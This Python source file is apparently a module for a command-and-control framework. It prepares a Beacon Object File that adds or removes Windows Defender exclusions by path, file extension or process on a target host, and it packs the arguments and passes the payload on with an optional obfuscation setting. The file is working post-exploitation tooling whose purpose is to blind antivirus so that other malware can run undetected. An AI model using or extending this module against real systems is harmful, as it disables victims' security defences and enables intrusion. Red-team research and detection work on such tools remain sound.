import base64

from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult
from simaptic.server.utils.bof_packer import Packer

# Upstream cGenerateDefenderExclusion.cpp subtracts 1 from each int before
# indexing: methodoptions[] = {ADD, REMOVE}; methodtypes[] = {PATH, EXT, PROC}.
_METHOD_MAP = {"add": 1, "remove": 2}
_EXCLUSION_TYPE_MAP = {"path": 1, "extension": 2, "process": 3}


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:

        arch = context.params.get("Architecture", "x64").lower()

        method = context.params.get("Method", "add").strip().lower()
        exclusion_type = context.params.get("ExclusionType", "path").strip().lower()
        exclusion_value = context.params.get("ExclusionValue", "")

        method_int = _METHOD_MAP.get(method, 1)
        exclusion_type_int = _EXCLUSION_TYPE_MAP.get(exclusion_type, 1)

        obj_path = context.module.bof.x86 if arch == "x86" else context.module.bof.x64
        bof_data = context.read_source_bytes(obj_path)
        b64_bof_data = base64.b64encode(bof_data).decode("utf-8")

        # Upstream reads itemToExclude as wchar_t* via BeaconDataExtract;
        # addWstr writes UTF-16LE + NUL, which is what wchar_t* expects on Windows.
        packer = Packer()
        packer.addint(method_int)
        packer.addint(exclusion_type_int)
        packer.addWstr(exclusion_value)

        output = context.main_menu.modulesv2.format_bof_output(
            bof_data_b64=b64_bof_data,
            hex_data=packer.getbuffer_data(),
            beacon_language=context.beacon_language,
            obfuscate=context.obfuscate,
        )
        if isinstance(output, ModuleResult):
            return output
        return ModuleResult(data=output)
